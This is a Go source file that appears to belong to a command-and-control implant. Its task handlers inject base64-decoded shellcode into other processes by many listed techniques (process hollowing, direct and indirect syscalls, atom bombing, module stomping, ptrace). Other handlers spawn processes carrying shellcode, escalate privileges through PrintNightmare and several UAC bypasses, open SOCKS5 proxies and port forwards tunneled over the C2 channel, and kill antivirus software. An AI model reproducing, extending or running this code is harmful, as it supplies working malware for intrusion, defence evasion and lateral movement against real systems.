//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"encoding/base64"
	"fmt"
	"runtime"
	"strconv"
	"strings"
)

func handleInject(task Task, res *TaskResult) {
	parts := strings.Split(task.Command, "|")
	if len(parts) < 2 {
		res.Error = "format: pid|technique"
		return
	}
	pid, _ := strconv.Atoi(parts[0])
	tech := parts[1]
	shellcode, _ := base64.StdEncoding.DecodeString(task.Data)
	lastHollowHost = ""
	err := injectProcess(uint32(pid), shellcode, tech)
	if err != nil {
		res.Error = err.Error()
	} else if strings.EqualFold(strings.TrimSpace(tech), "hollow") && lastHollowHost != "" {
		res.Output = "inject success via " + lastHollowHost
	} else {
		res.Output = "inject success"
	}
}

func handleInjectMethods(task Task, res *TaskResult) {
	if runtime.GOOS == "windows" {
		res.Output = `Available injection methods (Windows):
  createremotethread (crt, remote) - CreateRemoteThread (kernel32)
  ntcreatethreadex (ntct, nt) - NtCreateThreadEx (direct syscall)
  ntcreatethreadex_indirect (ntcti, nti) - NtCreateThreadEx (indirect syscall)
  apc (queueapc) - QueueUserAPC to existing thread
  earlybird - CreateProcess suspended + APC + ResumeThread
  threadless (tl) - SetThreadContext RIP overwrite (no new thread)
  syscall (hellsgate, direct) - Hell's Gate direct syscall + CreateRemoteThread
  indirect - Indirect syscall through ntdll gadget + NtCreateThreadEx
  hollow - Process hollowing (suspend + unmap + write + resume, random benign host)
  hijack - Thread hijacking (suspend + set RIP + resume)
  atom - Atom bombing (section + global atom + APC)
  txf - Transacted hollowing (TxF file + CreateProcess)
  stomp - Module stomping (overwrite module code + remote thread)`
	} else if runtime.GOOS == "linux" {
		res.Output = `Available injection methods (Linux):
  ptrace (ptrace_pokedata) - Ptrace POKEDATA injection into remote process
  mem (proc_mem) - Write to /proc/pid/mem for process injection
  process_vm_writev (vm_writev) - process_vm_writev syscall injection
  ld_preload - LD_PRELOAD-based injection into spawned process`
	} else if runtime.GOOS == "darwin" {
		res.Output = `Available injection methods (macOS):
  ptrace (pt_attachexc) - Ptrace-based injection (requires SIP disabled or entitlement)
  task_for_pid (mach_vm) - Mach VM injection (requires root/entitlement)`
	} else {
		res.Output = "No injection methods available for this platform"
	}
}

func handleSpawn(task Task, res *TaskResult) {
	parts := strings.SplitN(task.Command, "|", 3)
	// No operator target leaves targetExe empty on purpose: spawnProcess then
	// applies the session's spawnto before its own platform default, which is
	// the whole point of `set_spawnto`. Pre-filling a default here would make
	// the session value unreachable.
	targetExe := ""
	technique := "CreateRemoteThread"
	if len(parts) > 0 && parts[0] != "" {
		targetExe = parts[0]
	}
	if len(parts) > 1 && parts[1] != "" {
		technique = parts[1]
	}
	var shellcode []byte
	if len(parts) > 2 && parts[2] != "" {
		var err error
		shellcode, err = base64.StdEncoding.DecodeString(parts[2])
		if err != nil {
			res.Error = "failed to decode shellcode: " + err.Error()
			return
		}
	}
	result := spawnProcess(targetExe, shellcode, technique)
	res.Output = result
}

func handleShinject(task Task, res *TaskResult) {
	parts := strings.SplitN(task.Command, "|", 2)
	if len(parts) < 1 {
		res.Error = "format: pid|technique"
		return
	}
	pid, _ := strconv.Atoi(parts[0])
	tech := "createremotethread"
	if len(parts) > 1 && parts[1] != "" {
		tech = parts[1]
	}
	shellcode, _ := base64.StdEncoding.DecodeString(task.Data)
	if len(shellcode) == 0 {
		res.Error = "empty shellcode in task.Data"
		return
	}
	// Platform-specific default tech
	if runtime.GOOS == "linux" && tech == "createremotethread" {
		tech = "ptrace"
	} else if runtime.GOOS == "darwin" && tech == "createremotethread" {
		tech = "ptrace"
	}
	err := injectProcess(uint32(pid), shellcode, tech)
	if err != nil {
		res.Error = err.Error()
	} else {
		res.Output = "shellcode injected"
	}
}

func handleShspawn(task Task, res *TaskResult) {
	// As with spawn: the operator's target wins, then the session spawnto, then
	// spawnProcess's platform default. Only the technique is OS-specific here.
	targetExe := task.Command
	tech := ""
	switch runtime.GOOS {
	case "windows":
		tech = "apc"
	case "linux", "darwin":
		tech = "ptrace"
	}
	shellcode, _ := base64.StdEncoding.DecodeString(task.Data)
	if len(shellcode) == 0 {
		res.Error = "empty shellcode in task.Data"
		return
	}
	result := spawnProcess(targetExe, shellcode, tech)
	res.Output = result
}

func handleElevate(task Task, res *TaskResult) {
	out, err := elevate(task.Command)
	if err != nil {
		res.Error = err.Error()
	} else {
		res.Output = out
	}
}

func handleElevatePrintNightmare(task Task, res *TaskResult) {
	out, err := elevatePrintNightmare(task.Command)
	if err != nil {
		res.Error = err.Error()
	} else {
		res.Output = out
	}
}

func handleUACBypass(task Task, res *TaskResult) {
	parts := strings.SplitN(task.Command, "|", 2)
	method := parts[0]
	payload := ""
	if len(parts) > 1 {
		payload = parts[1]
	}
	out, err := uacBypass(method, payload)
	if err != nil {
		res.Error = err.Error()
		return
	}
	res.Output = out
}

// UAC sub-methods used by elevate()
func handleFodhelper(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "Windows only"
		return
	}
	if err := tryUACBypass("fodhelper", task.Command); err != nil {
		res.Error = "fodhelper failed: " + err.Error()
		return
	}
	res.Output = "fodhelper triggered"
}

func handleSluiUAC(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "Windows only"
		return
	}
	if err := tryUACBypass("slui", task.Command); err != nil {
		res.Error = "slui failed: " + err.Error()
		return
	}
	res.Output = "slui triggered"
}

func handleEventvwrUAC(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "Windows only"
		return
	}
	if err := tryUACBypass("eventvwr", task.Command); err != nil {
		res.Error = "eventvwr failed: " + err.Error()
		return
	}
	res.Output = "eventvwr triggered"
}

func handleComputerDefaultsUAC(task Task, res *TaskResult) {
	if runtime.GOOS != "windows" {
		res.Error = "Windows only"
		return
	}
	if err := tryUACBypass("computerdefaults", task.Command); err != nil {
		res.Error = "computerdefaults failed: " + err.Error()
		return
	}
	res.Output = "computerdefaults triggered"
}

func handleSocks(task Task, res *TaskResult) {
	cmd := strings.TrimSpace(task.Command)
	if strings.EqualFold(cmd, "stop") || strings.HasPrefix(strings.ToLower(cmd), "stop") {
		arg := strings.TrimSpace(strings.TrimPrefix(cmd, "stop"))
		arg = strings.TrimPrefix(arg, ":")
		arg = strings.TrimSpace(arg)
		if err := stopSocksServer(arg); err != nil {
			res.Error = err.Error()
			return
		}
		res.Output = "SOCKS5 stopped"
		return
	}
	addr := cmd
	if addr == "" {
		addr = "0.0.0.0:1080"
	} else if !strings.Contains(addr, ":") {
		addr = "0.0.0.0:" + addr
	}
	if err := startSocksServer(addr); err != nil {
		res.Error = "SOCKS5 failed to start: " + err.Error()
		return
	}
	res.Output = "SOCKS5 started on " + addr + " (CONNECT/BIND/UDP ASSOCIATE; tunnel CIDRs apply when set)"
}

func handleRPortFwdStart(task Task, res *TaskResult) {
	parts := strings.SplitN(task.Command, "|", 2)
	if len(parts) < 2 {
		res.Error = "format: lport|forwardHost:forwardPort"
		return
	}
	lport, err := strconv.Atoi(strings.TrimSpace(parts[0]))
	if err != nil {
		res.Error = "invalid lport: " + parts[0]
		return
	}
	addr, err := startRPortForward(lport, strings.TrimSpace(parts[1]))
	if err != nil {
		res.Error = err.Error()
		return
	}
	res.Output = fmt.Sprintf("rportfwd listening on %s -> %s", addr, parts[1])
}

func handleRPortFwdStop(task Task, res *TaskResult) {
	lport, err := strconv.Atoi(strings.TrimSpace(task.Command))
	if err != nil {
		res.Error = "usage: rportfwd_stop <lport>"
		return
	}
	activeConns, err := stopRPortForward(lport)
	if err != nil {
		res.Error = err.Error()
		return
	}
	if activeConns > 0 {
		res.Output = fmt.Sprintf("rportfwd on :%d stopped (%d active bridge(s) closed)", lport, activeConns)
	} else {
		res.Output = fmt.Sprintf("rportfwd on :%d stopped", lport)
	}
}

// handleLPortFwdStart binds a loopback listener on the agent and tunnels every
// accepted connection through the C2 channel; the teamserver dials the final
// target. Parameter format matches rportfwd: "<lport>|<targetHost:targetPort>".
func handleLPortFwdStart(task Task, res *TaskResult) {
	parts := strings.SplitN(task.Command, "|", 2)
	if len(parts) < 2 {
		res.Error = "format: lport|targetHost:targetPort"
		return
	}
	lport, err := strconv.Atoi(strings.TrimSpace(parts[0]))
	if err != nil {
		res.Error = "invalid lport: " + parts[0]
		return
	}
	addr, err := startLPortForward(lport, strings.TrimSpace(parts[1]))
	if err != nil {
		res.Error = err.Error()
		return
	}
	res.Output = fmt.Sprintf("lportfwd listening on %s (tunneled) -> %s", addr, parts[1])
}

func handleLPortFwdStop(task Task, res *TaskResult) {
	lport, err := strconv.Atoi(strings.TrimSpace(task.Command))
	if err != nil {
		res.Error = "usage: lportfwd_stop <lport>"
		return
	}
	activeConns, err := stopLPortForward(lport)
	if err != nil {
		res.Error = err.Error()
		return
	}
	if activeConns > 0 {
		res.Output = fmt.Sprintf("lportfwd on :%d stopped (%d tunneled connection(s) closed)", lport, activeConns)
	} else {
		res.Output = fmt.Sprintf("lportfwd on :%d stopped", lport)
	}
}

func handleKillAV(task Task, res *TaskResult) {
	out, err := killAV()
	if err != nil {
		res.Error = err.Error()
	} else {
		res.Output = out
	}
}
